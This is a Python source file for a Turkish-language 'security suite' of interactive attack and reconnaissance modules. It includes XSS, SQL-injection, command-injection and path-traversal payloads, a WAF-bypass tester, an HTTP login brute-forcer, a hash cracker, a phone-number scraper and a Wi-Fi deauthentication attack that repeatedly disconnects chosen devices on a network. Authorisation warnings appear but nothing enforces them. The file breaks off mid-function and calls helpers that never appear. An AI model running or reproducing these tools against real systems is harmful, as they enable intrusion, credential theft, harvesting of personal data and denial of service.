#!/usr/bin/env python3
# ============================================================
#  MarkOs Security Suite v2.0 — 42 Modullu Pentest & Analiz
#  Kurulum: pip install requests colorama
#  UYARI: Yalnizca YAZILI IZINLI test ortamlarinda kullanin.
#         TCK 244 — yetkisiz erisim suctur.
# ============================================================
import os
import sys
import re
import ssl
import json
import time
import math
import base64
import hashlib
import socket
import struct
import random
import string
import threading
import subprocess
from datetime import datetime, timezone
from urllib.parse import urlparse, urlencode, parse_qsl, urlunparse

try:
    import requests
    import urllib3
    import colorama
    from colorama import Fore, Style
    colorama.init(autoreset=True)
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError as e:
    print(f"Eksik kutuphane: {e}\nKurulum: pip install requests colorama")
    sys.exit(1)

TIMEOUT = 8
session = requests.Session()
session.headers.update({"User-Agent": "MarkOs-SecuritySuite/2.0 (Authorized Pentest)"})
session.verify = False


# ---------------- yardimcilar ----------------
def temizle():
    os.system("cls" if os.name == "nt" else "clear")


def banner():
    print(Fore.RED + r"""
  __  __       _  ___  ___
 |  \/  | __ _/ |/ _ \/ __|   ___ ___  _ __ ___  _ __
 | |\/| |/ _` | | | | \__ \  / __/ _ \| '_ ` _ \| '_ \
 | |  | | (_| | | |_| |___/ | (_| (_) | | | | | | |_) |
 |_|  |_|\__,_|_|\___/|      \___\___/|_| |_| |_| .__/
                                                |_|
""" + Fore.BLUE + "  MarkOs Security" + Fore.MAGENTA + " | MarkOs Analyzers" +
          Fore.YELLOW + f"\n  REPO: {Fore.RED}memetcanwq31-ship-it" +
          Fore.CYAN + f"\n  {datetime.now():%Y-%m-%d %H:%M} | v2.0 | 42 modul")
    print(Fore.RED + "\n  [!] Yalnizca yetkili test ortamlarinda kullanin. TCK 244 uygundur.\n")


def hedef_normalizle(hedef):
    if not hedef.startswith(("http://", "https://")):
        hedef = "http://" + hedef
    return hedef


def sor(text):
    return input(f"{Fore.YELLOW} [?] {text}: ").strip()


def baslik(txt):
    print(f"\n{Fore.MAGENTA}{'=' * 58}")
    print(f" {txt}")
    print(f"{'=' * 58}{Style.RESET_ALL}")


def param_ayikla(hedef):
    p = urlparse(hedef)
    return p, parse_qsl(p.query, keep_blank_values=True)


def degistir_gonder(p, params, ad, yeni_deger):
    q = [(k, yeni_deger if k == ad else v) for k, v in params]
    return urlunparse(p._replace(query=urlencode(q)))


# ============================================================
#  SAVUNMA / KEsIF MODULLERI (1-5)
# ============================================================

def acik_tespiti():
    baslik("ACIK TESPITI (Path / Dosya Enumerasyonu)")
    hedef = hedef_normalizle(sor("Hedef URL"))
    yollar = ["/admin", "/administrator", "/login", "/robots.txt", "/.env",
              "/.git/HEAD", "/backup.zip", "/phpinfo.php", "/server-status",
              "/wp-admin/", "/phpmyadmin/", "/config.php.bak", "/.htaccess"]
    bulunan = []
    print(Fore.CYAN + f"[*] {len(yollar)} yol deneniyor...\n")
    for y in yollar:
        try:
            r = session.get(hedef.rstrip("/") + y, timeout=TIMEOUT, allow_redirects=False)
            if r.status_code in (200, 301, 302, 403):
                renk = Fore.GREEN if r.status_code == 200 else Fore.YELLOW
                print(f"  {renk}[{r.status_code}] {y}  ({len(r.content)} bayt)")
                if r.status_code == 200:
                    bulunan.append(y)
        except Exception:
            pass
    print(Fore.GREEN + f"\n[+] Tamamlandi. 200 donen: {len(bulunan)}")


def yuk_testi():
    baslik("PENTEST YUK TESTI (limit kontrollu)")
    print(Fore.RED + " [!] Yalnizca KENDI/YETKILI sunucuda. TCK 244/246.")
    hedef = hedef_normalizle(sor("Hedef URL"))
    sure = min(int(sor("Sure (sn, max 30)") or "10"), 30)
    thread_sayisi = min(int(sor("Thread (max 20)") or "10"), 20)
    durdur = threading.Event()
    istat = {"ok": 0, "hata": 0}
    kilit = threading.Lock()

    def worker():
        while not durdur.is_set():
            try:
                session.get(hedef, timeout=5)
                with kilit:
                    istat["ok"] += 1
            except Exception:
                with kilit:
                    istat["hata"] += 1

    ts = [threading.Thread(target=worker, daemon=True) for _ in range(thread_sayisi)]
    t0 = time.time()
    for t in ts: t.start()
    time.sleep(sure)
    durdur.set()
    for t in ts: t.join(timeout=3)
    toplam = istat["ok"] + istat["hata"]
    print(Fore.GREEN + f"[+] Basarili: {istat['ok']} | Hata: {istat['hata']}")
    print(Fore.BLUE + f"[i] RPS: {toplam / max(time.time() - t0, 0.001):.1f}")
    if istat["hata"] > istat["ok"]:
        print(Fore.YELLOW + "[!] Hata orani yuksek -> rate limit / koruma devrede")


def subdomain_analiz():
    baslik("SUBDOMAIN ANALIZI")
    hedef = sor("Hedef domain")
    hedef = urlparse(hedef).netloc.split(":")[0] if "://" in hedef else hedef
    altlar = ["www", "mail", "ftp", "admin", "portal", "dev", "test", "api",
              "vpn", "webmail", "remote", "cpanel", "blog", "shop", "app",
              "cdn", "static", "support", "docs", "staging"]
    print(Fore.CYAN + f"[*] {len(altlar)} subdomain deneniyor...\n")

    def dene(sub):
        try:
            return (f"{sub}.{hedef}", socket.gethostbyname(f"{sub}.{hedef}"))
        except socket.gaierror:
            return None

    sonuc = [r for r in (dene(s) for s in altlar) if r]
    for host, ip in sorted(sonuc):
        print(f"  {Fore.GREEN}[+] {host:<30} -> {ip}")
    print(Fore.BLUE + f"\n[i] {len(sonuc)} subdomain cozuldu")


def sizma_testi():
    baslik("SIZMA TESTI ONCESI FOOTPRINT")
    hedef = hedef_normalizle(sor("Hedef (domain/URL)"))
    host = urlparse(hedef).netloc.split(":")[0]
    try:
        ip = socket.gethostbyname(host)
        print(f"  {Fore.GREEN}[+] IP: {ip}")
    except Exception as e:
        print(Fore.RED + f"[!] Cozumlenemedi: {e}")
        return
    try:
        r = session.get(hedef, timeout=TIMEOUT)
        print(f"  {Fore.BLUE}[i] HTTP {r.status_code}")
        for h in ("Server", "X-Powered-By", "X-AspNet-Version"):
            if h in r.headers:
                print(f"  {Fore.YELLOW}[!] {h}: {r.headers[h]} (bilgi sizintisi)")
        for h in ("Strict-Transport-Security", "Content-Security-Policy",
                  "X-Frame-Options", "X-Content-Type-Options", "Referrer-Policy"):
            if h not in r.headers:
                print(f"  {Fore.RED}[!] EKSIK: {h}")
    except Exception as e:
        print(Fore.RED + f"[!] HTTP hatasi: {e}")


def adli_bilisim():
    baslik("ADLI BILISIM (yerel denetim)")
    print(Fore.CYAN + "[*] Yerel acik portlar:\n")
    try:
        if os.name == "nt":
            out = os.popen("netstat -an").read()
        else:
            out = os.popen("ss -tuln 2>/dev/null || netstat -tuln").read()
        print(out[:3000])
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


# ============================================================
#  SALDIRI TESPIT MODULLERI (6-12, 16)
# ============================================================

def xss_injection():
    baslik("XSS INJECTION (Reflected)")
    hedef = sor("Hedef URL (parametreli)")
    p, params = param_ayikla(hedef)
    if not params:
        print(Fore.RED + "[!] URL'de parametre yok (orn: ?q=test)")
        return
    payloadlar = ["<script>alert(1)</script>", '"><svg/onload=alert(1)>',
                  "'><img src=x onerror=alert(1)>", "<details open ontoggle=alert(1)>"]
    bulundu = 0
    for ad, _ in params:
        for pl in payloadlar:
            try:
                r = session.get(degistir_gonder(p, params, ad, pl), timeout=TIMEOUT)
                if pl in r.text:
                    bulundu += 1
                    print(f"  {Fore.GREEN}[+++][REFLEKTE] {ad} = {pl}")
                    break
                elif r.status_code in (403, 406, 429):
                    print(f"  {Fore.YELLOW}[!] WAF/engel ({r.status_code}) - {ad}")
                    break
            except Exception:
                continue
    if not bulundu:
        print(Fore.YELLOW + "[-] Reflected XSS bulunamadi")


def sqli_injection():
    baslik("SQLI INJECTION (Error-Based Tespit)")
    hedef = sor("Hedef URL (parametreli)")
    p, params = param_ayikla(hedef)
    if not params:
        print(Fore.RED + "[!] URL'de parametre yok")
        return
    imzalar = ["you have an error in your sql syntax", "warning: mysql",
               "unclosed quotation mark", "quoted string not properly terminated",
               "pg_query()", "psql:", "sqlite3.", "ora-01756", "ora-00933",
               "mysql_fetch", "mysqli", "syntax error at or near"]
    for ad, _ in params:
        girdi = "' " + "".join(random.choices(string.ascii_letters, k=8))
        try:
            r = session.get(degistir_gonder(p, params, ad, girdi), timeout=TIMEOUT)
            govde = r.text.lower()
            hit = next((i for i in imzalar if i in govde), None)
            if hit:
                print(f"  {Fore.GREEN}[+++][SQLI] {ad} -> '{hit}'")
            else:
                print(f"  {Fore.YELLOW}[-] {ad}: imza yok")
        except Exception as e:
            print(Fore.RED + f"[!] {e}")


def csrf_denetim():
    baslik("CSRF Koruma Denetimi")
    hedef = hedef_normalizle(sor("Hedef form URL"))
    try:
        r = session.get(hedef, timeout=TIMEOUT)
        formlar = re.findall(r"<form[^>]*>.*?</form>", r.text, re.DOTALL | re.IGNORECASE)
        print(f"  {Fore.BLUE}[i] {len(formlar)} form bulundu")
        for i, f in enumerate(formlar, 1):
            method = re.search(r'method="([^"]*)"', f, re.IGNORECASE)
            token = re.search(r'name="[^"]*(?:csrf|token|_token)[^"]*"', f, re.IGNORECASE)
            print(f"  Form #{i}: method={method.group(1) if method else 'GET'} | "
                  f"token: {'VAR' if token else Fore.RED + 'YOK -> CSRF riski'}")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def command_exploit():
    baslik("COMMAND INJECTION Tespiti")
    hedef = sor("Hedef URL (parametreli)")
    p, params = param_ayikla(hedef)
    if not params:
        print(Fore.RED + "[!] Parametre yok")
        return
    imza = "markoscmd9x7test"
    for ad, _ in params:
        bulundu = False
        for op in ("; echo ", "| echo ", "&& echo ", "`echo ", "$(echo "):
            pl = f"{op}{imza}"
            try:
                r = session.get(degistir_gonder(p, params, ad, pl), timeout=TIMEOUT)
                if imza in r.text:
                    print(f"  {Fore.GREEN}[+++][KOMUT INJEKSIYON] {ad} -> {pl}")
                    bulundu = True
                    break
            except Exception:
                continue
        if not bulundu:
            print(f"  {Fore.YELLOW}[-] {ad}: sinyal yok")


def waf_bypass():
    baslik("WAF BYPASS")
    hedef = hedef_normalizle(sor("Hedef URL"))
    try:
        baz = session.get(hedef, timeout=TIMEOUT)
        h = {k.lower(): v for k, v in baz.headers.items()}
        imza_tablo = {"Cloudflare": ["cf-ray", "cloudflare"], "AWS WAF": ["x-amzn-requestid"],
                      "Akamai": ["x-akamai-transformed"], "Imperva": ["x-iinfo", "incap_ses"],
                      "Sucuri": ["x-sucuri-id"], "ModSecurity": ["mod_security"]}
        waf = next((ad for ad, imzalar in imza_tablo.items()
                    if any(i in h or i in str(baz.cookies).lower() for i in imzalar)), None)
        print(f"  {Fore.YELLOW if waf else Fore.BLUE}[i] WAF: {waf or 'imza yok'}")
        print(Fore.CYAN + "\n[*] Bypass denemeleri:")
        for v in ["<script>alert(1)</script>", "<ScRiPt>alert(1)</sCrIpT>",
                  "%3Cscript%3Ealert(1)%3C/script%3E", "<svg/onload=alert(1)>",
                  "<img src=x onerror=alert(1)//"]:
            try:
                r = session.get(hedef + ("&" if "?" in hedef else "?") + "q=" + v, timeout=TIMEOUT)
                gecti = v in r.text
                print(f"  {Fore.GREEN if gecti else Fore.RED}[{'+' if gecti else '-'}] "
                      f"{v[:38]:<40} {'GECTI' if gecti else 'engellendi'}")
            except Exception:
                pass
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def kolay_dusur():
    baslik("KOLAY CIHAZ DUSURME (Tek Tus)")
    print(Fore.YELLOW + " [!] Etki gecicidir; cihaz birkaç sn sonra geri baglanir.")
    print(Fore.YELLOW + " [!] KALICI engel: modem arayuzunden MAC filtreleme.\n")
    if os.name != "nt" and hasattr(os, "geteuid") and os.geteuid() != 0:
        print(Fore.RED + "[!] Root gerekli (tsu).")
        return
    my_ip, gw, iface = ag_bilgisi()
    temel = ".".join(my_ip.split(".")[:3])
    print(Fore.CYAN + f"[*] {temel}.0/24 taraniyor...\n")
    arp = {}
    try:
        with open("/proc/net/arp") as f:
            next(f)
            for line in f:
                q = line.split()
                if len(q) >= 4 and q[3] != "00:00:00:00:00:00":
                    arp[q[0]] = q[3]
    except Exception:
        pass
    canli, kilit = [], threading.Lock()

    def ping(ip):
        if subprocess.run(["ping", "-c", "1", "-W", "1", ip],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL).returncode == 0:
            with kilit:
                canli.append(ip)

    ts = [threading.Thread(target=ping, args=(f"{temel}.{i}",), daemon=True)
          for i in range(1, 255)]
    for t in ts: t.start()
    for t in ts: t.join()
    if not canli:
        print(Fore.RED + "[!] Cihaz bulunamadi.")
        return
    secenekler = []
    print(f"  {'No':<4}{'IP':<16}{'MAC':<20}{'Uretici':<16}")
    print("  " + "-" * 56)
    for ip in sorted(canli, key=lambda x: [int(o) for o in x.split(".")]):
        mac = arp.get(ip, "?")
        if ip == gw:
            print(f"  {'--':<4}{ip:<16}{mac:<20}(modem - atlandi)")
            continue
        secenekler.append((ip, mac))
        print(f"  {Fore.GREEN}{len(secenekler):<4}{Fore.WHITE}{ip:<16}{mac:<20}{Fore.CYAN}{vendor(mac)}")

    sec = input(f"\n{Fore.YELLOW} [?] Dusurulecek No (1 veya 1,3 gibi): ").strip()
    hedefler = [secenekler[int(s) - 1] for s in sec.split(",")
                if s.strip().isdigit() and 0 < int(s) <= len(secenekler)]
    if not hedefler:
        print(Fore.RED + "[!] Gecersiz secim.")
        return
    bssid = ap_bssid_bul(iface, gw)
    if not bssid:
        print(Fore.RED + "[!] BSSID bulunamadi.")
        return
    print(Fore.GREEN + f"[+] AP BSSID: {bssid}")

    subprocess.run(["ip", "link", "set", iface, "down"], stderr=subprocess.DEVNULL)
    r = subprocess.run(["iw", "dev", iface, "set", "type", "monitor"],
                       capture_output=True, text=True)
    subprocess.run(["ip", "link", "set", iface, "up"], stderr=subprocess.DEVNULL)
    if r.returncode != 0:
        print(Fore.RED + "[!] Wifi chip monitor mod desteklemiyor.")
        print(Fore.YELLOW + "    Cozum: modemden MAC engelle ya da Kali + USB adaptor.")
        return

    tur = int(sor("Kac tur? (0=sonsuz, cihaz baglaninca tekrar dusurur)") or "1")
    try:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
        s.bind((iface, 0))
        n = 0
        while tur == 0 or n < tur:
            n += 1
            for ip, mac in hedefler:
                pkt = (struct.pack("!H", 0x00C0) + b"\x00\x00"
                       + bytes.fromhex(mac.replace(":", ""))
                       + bytes.fromhex(bssid.replace(":", ""))
                       + bytes.fromhex(bssid.replace(":", ""))
                       + struct.pack("!H", 0) + struct.pack("!H", 7))
                for _ in range(10):
                    s.send(pkt)
                    time.sleep(0.05)
                print(Fore.RED + f"  [tur {n}] {ip} dusuruldu")
            if tur == 0:
                time.sleep(10)
    except KeyboardInterrupt:
        pass
    subprocess.run(["ip", "link", "set", iface, "down"], stderr=subprocess.DEVNULL)
    subprocess.run(["iw", "dev", iface, "set", "type", "managed"], stderr=subprocess.DEVNULL)
    subprocess.run(["ip", "link", "set", iface, "up"], stderr=subprocess.DEVNULL)
    print(Fore.GREEN + "[+] Bitti. Arayuz managed moda dondu.")


# ============================================================
#  YENI 26 MODUL (17-42)
# ============================================================

def dns_kayitlari():
    """[17] DNS kayitlari (DNS-over-HTTPS)"""
    baslik("DNS KAYITLARI (DoH)")
    domain = sor("Domain").replace("http://", "").replace("https://", "").split("/")[0]
    for tip in ("A", "AAAA", "MX", "NS", "TXT", "CNAME"):
        try:
            r = session.get(f"https://dns.google/resolve?name={domain}&type={tip}", timeout=10)
            cevap = [a.get("data") for a in r.json().get("Answer", [])]
            if cevap:
                print(f"  {Fore.GREEN}[+] {tip}: {'; '.join(cevap[:4])}")
            else:
                print(f"  {Fore.YELLOW}[-] {tip}: kayit yok")
        except Exception as e:
            print(Fore.RED + f"[!] {tip}: {e}")


def ip_geo():
    """[18] IP geo lokasyon"""
    baslik("IP GEO LOKASYON")
    ip = sor("IP adresi (bosta=benim IP)")
    if not ip:
        try:
            ip = session.get("https://api.ipify.org", timeout=10).text
        except Exception:
            ip = None
    if not ip:
        print(Fore.RED + "[!] IP alinamadi")
        return
    try:
        d = session.get(f"http://ip-api.com/json/{ip}", timeout=10).json()
        print(f"  {Fore.GREEN}[+] IP: {d.get('query')}")
        print(f"      Ulke: {d.get('country')} / {d.get('city')}")
        print(f"      ISP: {d.get('isp')}")
        print(f"      ASN: {d.get('as')}")
        print(f"      Konum: {d.get('lat')}, {d.get('lon')}")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def http_metod():
    """[19] HTTP metod denetimi (OPTIONS/TRACE/PUT)"""
    baslik("HTTP METOD DENETIMI")
    hedef = hedef_normalizle(sor("Hedef URL"))
    for m in ("OPTIONS", "TRACE", "PUT", "DELETE", "PATCH"):
        try:
            r = session.request(m, hedef, timeout=TIMEOUT)
            renk = Fore.RED if m in ("TRACE", "PUT") and r.status_code < 400 else Fore.GREEN
            print(f"  {renk}[{r.status_code}] {m}")
            if m == "OPTIONS" and "Allow" in r.headers:
                print(f"      Izinli: {r.headers['Allow']}")
            if m == "TRACE" and r.status_code == 200:
                print(f"      {Fore.RED}[!] TRACE acik -> Cross-Site Tracing riski")
        except Exception:
            pass


def dizin_bruteforce():
    """[20] Dizin bruteforce (thread'li)"""
    baslik("DIZIN BRUTEFORCE")
    hedef = hedef_normalizle(sor("Hedef URL")).rstrip("/")
    kelime = ["admin", "login", "dashboard", "backup", "uploads", "test", "dev",
              "config", "db", "sql", "old", "new", "beta", "panel", "api",
              "private", "secret", "tmp", "log", "logs", "console", "shell"]
    print(Fore.CYAN + f"[*] {len(kelime)} dizin deneniyor...\n")
    kilit = threading.Lock()

    def dene(d):
        for yol in (f"/{d}", f"/{d}/"):
            try:
                r = session.get(hedef + yol, timeout=TIMEOUT, allow_redirects=False)
                if r.status_code in (200, 301, 302, 403):
                    with kilit:
                        print(f"  {Fore.GREEN}[{r.status_code}] {yol}")
                    break
            except Exception:
                pass

    ts = [threading.Thread(target=dene, args=(d,)) for d in kelime]
    for t in ts: t.start()
    for t in ts: t.join()
    print(Fore.GREEN + "\n[+] Tamamlandi")


def tam_port_tarama():
    """[21] Tam port tarama (1-1024, thread'li)"""
    baslik("TAM PORT TARAMA (1-1024)")
    hedef = sor("Hedef IP")
    acik, kilit = [], threading.Lock()

    def dene(p):
        s = socket.socket()
        s.settimeout(0.5)
        if s.connect_ex((hedef, p)) == 0:
            with kilit:
                acik.append(p)
                print(f"  {Fore.RED}[!] ACIK: {p}")
        s.close()

    ts = [threading.Thread(target=dene, args=(p,)) for p in range(1, 1025)]
    for t in ts: t.start()
    for t in ts: t.join()
    print(Fore.GREEN + f"\n[+] {len(acik)} acik port: {acik}")


def banner_grab():
    """[22] Servis banner toplama"""
    baslik("BANNER GRABBER")
    hedef = sor("Hedef IP")
    for p in (21, 22, 25, 80, 110, 143, 443, 587, 993, 3306, 8080):
        try:
            s = socket.socket()
            s.settimeout(2)
            s.connect((hedef, p))
            s.send(b"HEAD / HTTP/1.0\r\n\r\n")
            banner = s.recv(512).decode(errors="ignore").splitlines()
            ilk = banner[0] if banner else "(bos)"
            print(f"  {Fore.GREEN}[+] {p}: {ilk[:70]}")
            s.close()
        except Exception:
            pass


def http_login_brute():
    """[23] HTTP form login denemesi (kendi lab ortami icin)"""
    baslik("HTTP LOGIN DENEMESI (lab)")
    hedef = hedef_normalizle(sor("Login form URL (POST)"))
    user_field = sor("Kullanici alan adi [username]") or "username"
    pass_field = sor("Sifre alan adi [password]") or "password"
    users = sor("User listesi dosya (bosa varsayilan)").strip()
    users = open(users).read().splitlines() if users else ["admin", "test", "root"]
    passes = sor("Sifre listesi dosya").strip()
    passes = open(passes).read().splitlines() if passes else \
        ["admin", "123456", "password", "admin123", "test", "1234"]
    print(Fore.CYAN + f"[*] {len(users)}x{len(passes)} deneme...\n")
    for u in users:
        for pw in passes:
            try:
                r = session.post(hedef, data={user_field: u, pass_field: pw}, timeout=TIMEOUT)
                # basarili giris genelde redirect ya da farkli govde
                if r.status_code in (301, 302) or "logout" in r.text.lower() \
                        or "welcome" in r.text.lower():
                    print(f"  {Fore.GREEN}[+++][GECERLI] {u}:{pw} (HTTP {r.status_code})")
            except Exception:
                pass
    print(Fore.BLUE + "[i] Deneme bitti (yanit imzasiyla dogrulama manuel yapilmali)")


def open_redirect():
    """[24] Open redirect testi"""
    baslik("OPEN REDIRECT TESTI")
    hedef = sor("Hedef URL (parametreli, orn ?url=...)")
    p, params = param_ayikla(hedef)
    if not params:
        print(Fore.RED + "[!] Parametre yok")
        return
    yonlendirmeler = ["https://evil.example.com", "//evil.example.com",
                      "https:/\\evil.example.com", "https://%2f%2fevil.example.com"]
    for ad, _ in params:
        for y in yonlendirmeler:
            try:
                r = session.get(degistir_gonder(p, params, ad, y), timeout=TIMEOUT,
                                allow_redirects=False)
                loc = r.headers.get("Location", "")
                if r.status_code in (301, 302) and "evil.example" in loc:
                    print(f"  {Fore.GREEN}[+++][REDIRECT] {ad} -> {loc}")
                    break
            except Exception:
                pass
        else:
            print(f"  {Fore.YELLOW}[-] {ad}: redirect yok")


def lfi_test():
    """[25] LFI/Path traversal testi"""
    baslik("LFI / PATH TRAVERSAL TESTI")
    hedef = sor("Hedef URL (parametreli, orn ?page=hakkinda)")
    p, params = param_ayikla(hedef)
    if not params:
        print(Fore.RED + "[!] Parametre yok")
        return
    payloadlar = ["../../../../etc/passwd", "....//....//....//etc/passwd",
                  "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                  "php://filter/convert.base64-encode/resource=index.php"]
    for ad, _ in params:
        for pl in payloadlar:
            try:
                r = session.get(degistir_gonder(p, params, ad, pl), timeout=TIMEOUT)
                if "root:" in r.text and ":/bin/" in r.text:
                    print(f"  {Fore.GREEN}[+++][LFI] {ad} -> /etc/passwd okundu! ({pl[:40]})")
                    break
                if pl.startswith("php://") and len(r.text) > 0:
                    try:
                        if base64.b64decode(re.search(r"[A-Za-z0-9+/=]{40,}", r.text).group(0),
                                            validate=False)[:5]:
                            print(f"  {Fore.GREEN}[+++][LFI-FILTER] {ad} -> kaynak base64 alindi")
                            break
                    except Exception:
                        pass
            except Exception:
                pass
        else:
            print(f"  {Fore.YELLOW}[-] {ad}: LFI sinyali yok")


def cookie_denetim():
    """[26] Cookie guvenlik bayraklari"""
    baslik("COOKIE GUVENLIK DENETIMI")
    hedef = hedef_normalizle(sor("Hedef URL"))
    try:
        r = session.get(hedef, timeout=TIMEOUT)
        raw = r.headers.get("Set-Cookie", "")
        if not raw:
            print(Fore.YELLOW + "[-] Set-Cookie yok")
            return
        for c in raw.split(","):
            c = c.strip()
            if not c or "=" not in c:
                continue
            ad = c.split("=")[0]
            bayraklar = []
            if "Secure" not in c:
                bayraklar.append(Fore.RED + "Secure YOK")
            if "HttpOnly" not in c:
                bayraklar.append(Fore.RED + "HttpOnly YOK")
            if "SameSite" not in c:
                bayraklar.append(Fore.YELLOW + "SameSite YOK")
            print(f"  {Fore.CYAN}{ad:<24} {' | '.join(bayraklar) if bayraklar else Fore.GREEN + 'OK'}")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def cms_tespit():
    """[27] CMS tespiti"""
    baslik("CMS TESPITI")
    hedef = hedef_normalizle(sor("Hedef URL"))
    imzalar = {"WordPress": ["wp-content", "wp-includes"],
               "Joomla": ["/components/com_", "joomla!"],
               "Drupal": ["drupal.js", "Drupal.settings"],
               "Magento": ["Magento", "mage/"],
               "PrestaShop": ["prestashop"],
               "Ghost": ["ghost-sdk", "ghost.min.js"],
               "Squarespace": ["squarespace"],
               "Wix": ["wixstatic", "wix.com"]}
    try:
        r = session.get(hedef, timeout=TIMEOUT)
        govde = r.text.lower()
        bulunan = [ad for ad, imzalar2 in imzalar.items()
                   if any(i.lower() in govde for i in imzalar2)]
        if bulunan:
            print(f"  {Fore.GREEN}[+] CMS: {', '.join(bulunan)}")
        else:
            print(Fore.YELLOW + "[-] CMS imzasi yok (statik/ozel)")
        gen = re.search(r'<meta[^>]+name=["\']generator["\'][^>]+content=["\'](.*?)["\']',
                        r.text, re.IGNORECASE)
        if gen:
            print(f"  {Fore.CYAN}[i] Generator: {gen.group(1)}")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def wordpress_enum():
    """[28] WordPress kullanici/eklenti enum"""
    baslik("WORDPRESS ENUMERATION")
    hedef = hedef_normalizle(sor("WP site URL")).rstrip("/")
    try:
        r = session.get(f"{hedef}/wp-json/wp/v2/users", timeout=TIMEOUT)
        if r.status_code == 200:
            for u in r.json():
                print(f"  {Fore.GREEN}[+] Kullanici: {u.get('slug')} (id:{u.get('id')})")
        else:
            print(Fore.YELLOW + "[-] REST API kapali, ?author=N deneniyor...")
            for i in range(1, 6):
                ra = session.get(f"{hedef}/?author={i}", timeout=TIMEOUT, allow_redirects=True)
                m = re.search(r"/author/([^/\"]+)", ra.text)
                if m:
                    print(f"  {Fore.GREEN}[+] author={i}: {m.group(1)}")
        r2 = session.get(f"{hedef}/wp-json/", timeout=TIMEOUT)
        if r2.status_code == 200:
            eklentiler = set(re.findall(r"wp-content/plugins/([\w-]+)", r2.text))
            if eklentiler:
                print(f"  {Fore.CYAN}[i] Eklenti izleri: {', '.join(list(eklentiler)[:8])}")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def sitemap_analiz():
    """[29] sitemap.xml link analizi"""
    baslik("SITEMAP ANALIZI")
    hedef = hedef_normalizle(sor("Hedef URL")).rstrip("/")
    try:
        r = session.get(f"{hedef}/sitemap.xml", timeout=TIMEOUT)
        linkler = re.findall(r"<loc>(.*?)</loc>", r.text)
        print(f"  {Fore.GREEN}[+] {len(linkler)} URL bulundu")
        gizli = [l for l in linkler if any(k in l.lower()
                 for k in ("admin", "login", "test", "dev", "backup", "panel"))]
        for g in gizli[:10]:
            print(f"  {Fore.YELLOW}[!] Ilginc: {g}")
        for l in linkler[:10]:
            print(f"      {l}")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def telefon_hasat():
    """[30] Sayfadan telefon numarasi hasat"""
    baslik("TELEFON NUMARASI HASAT")
    hedef = hedef_normalizle(sor("Hedef URL"))
    try:
        r = session.get(hedef, timeout=TIMEOUT)
        desen = re.findall(r"(?:\+90|0)?\s?5\d{2}[\s.-]?\d{3}[\s.-]?\d{2}[\s.-]?\d{2}"
                           r"|\+?\d[\d\s().-]{8,}\d", r.text)
        numaralar = sorted(set(n.strip() for n in desen if len(re.sub(r"\D", "", n)) >= 10))
        if numaralar:
            print(f"  {Fore.GREEN}[+] {len(numaralar)} numara:")
            for n in numaralar[:15]:
                print(f"      {n}")
        else:
            print(Fore.YELLOW + "[-] Numara bulunamadi")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def mac_vendor_sorgu():
    """[31] MAC vendor sorgu (api.macvendors.com)"""
    baslik("MAC VENDOR SORGU")
    mac = sor("MAC adresi (aa:bb:cc:dd:ee:ff)")
    try:
        r = session.get(f"https://api.macvendors.com/{mac}", timeout=10)
        if r.status_code == 200:
            print(f"  {Fore.GREEN}[+] Uretici: {r.text}")
        else:
            print(Fore.YELLOW + "[-] Kayit yok")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def sertifika_monitor():
    """[32] Coklu domain sertifika bitis takibi"""
    baslik("SERTIFIKA BITIS MONITORU")
    giris = sor("Domainler (virgul ile: a.com,b.com)")
    for domain in [d.strip() for d in giris.split(",") if d.strip()]:
        try:
            ctx = ssl.create_default_context()
            with socket.create_connection((domain, 443), timeout=5) as s:
                with ctx.wrap_socket(s, server_hostname=domain) as ss:
                    cert = ss.getpeercert()
                    bitis = datetime.strptime(cert["notAfter"], "%b %d %H:%M:%S %Y %Z")
                    gun = (bitis - datetime.now(timezone.utc).replace(tzinfo=None)).days
                    renk = Fore.GREEN if gun > 20 else Fore.RED
                    print(f"  {renk}[{'+' if gun > 20 else '!'}] {domain}: {gun} gun kaldi")
        except Exception as e:
            print(Fore.RED + f"[-] {domain}: {e}")


def hash_kirici():
    """[33] Hash kirici (sozluk, md5/sha1/sha256)"""
    baslik("HASH KIRICI (sozluk saldirisi)")
    h = sor("Hash degeri").strip().lower()
    sozluk = sor("Wordlist dosya (bosa varsayilan)").strip()
    kelimeler = open(sozluk, errors="ignore").read().splitlines() if sozluk else \
        ["123456", "password", "admin", "test", "1234", "qwerty", "letmein",
         "abc123", "markos", "sifre123", "root", "toor", "0000", "111111"]
    algoritma = {32: hashlib.md5, 40: hashlib.sha1, 64: hashlib.sha256}.get(len(h))
    if not algoritma:
        print(Fore.RED + "[!] Hash uzunlugu taninmadi (32/40/64 olmali)")
        return
    print(Fore.CYAN + f"[*] {algoritma().name} kirisiliyor ({len(kelimeler)} aday)...")
    for k in kelimeler:
        if algoritma(k.encode()).hexdigest() == h:
            print(f"  {Fore.GREEN}[+++] KIRILDI: {k}")
            return
    print(Fore.YELLOW + "[-] Sozlukte bulunamadi")


def hash_tanici():
    """[34] Hash tip tanici"""
    baslik("HASH TIP TANICI")
    h = sor("Hash").strip()
    tipler = {32: "MD5 / NTLM / MD4", 40: "SHA-1", 56: "SHA-224", 64: "SHA-256",
              96: "SHA-384", 128: "SHA-512", 34: "bcrypt ($2y$...)",
              60: "bcrypt", 98: "argon2", 4 + 32: "MD5(salt kısa)"}
    tip = tipler.get(len(h), "bilinmiyor")
    if h.startswith("$2"):
        tip = "bcrypt"
    elif h.startswith("$argon2"):
        tip = "Argon2"
    elif h.startswith("$6$"):
        tip = "SHA-512-crypt"
    print(f"  {Fore.GREEN}[+] Uzunluk: {len(h)} -> {tip}")


def sifre_uretici():
    """[35] Sifre uretici + guclulik olcer"""
    baslik("SIFRE URETICI / OLCER")
    uzunluk = int(sor("Uzunluk [16]") or "16")
    semboller = sor("Semboller olsun mu? (e/h) [e]").lower() != "h"
    havuz = string.ascii_letters + string.digits + (string.punctuation if semboller else "")
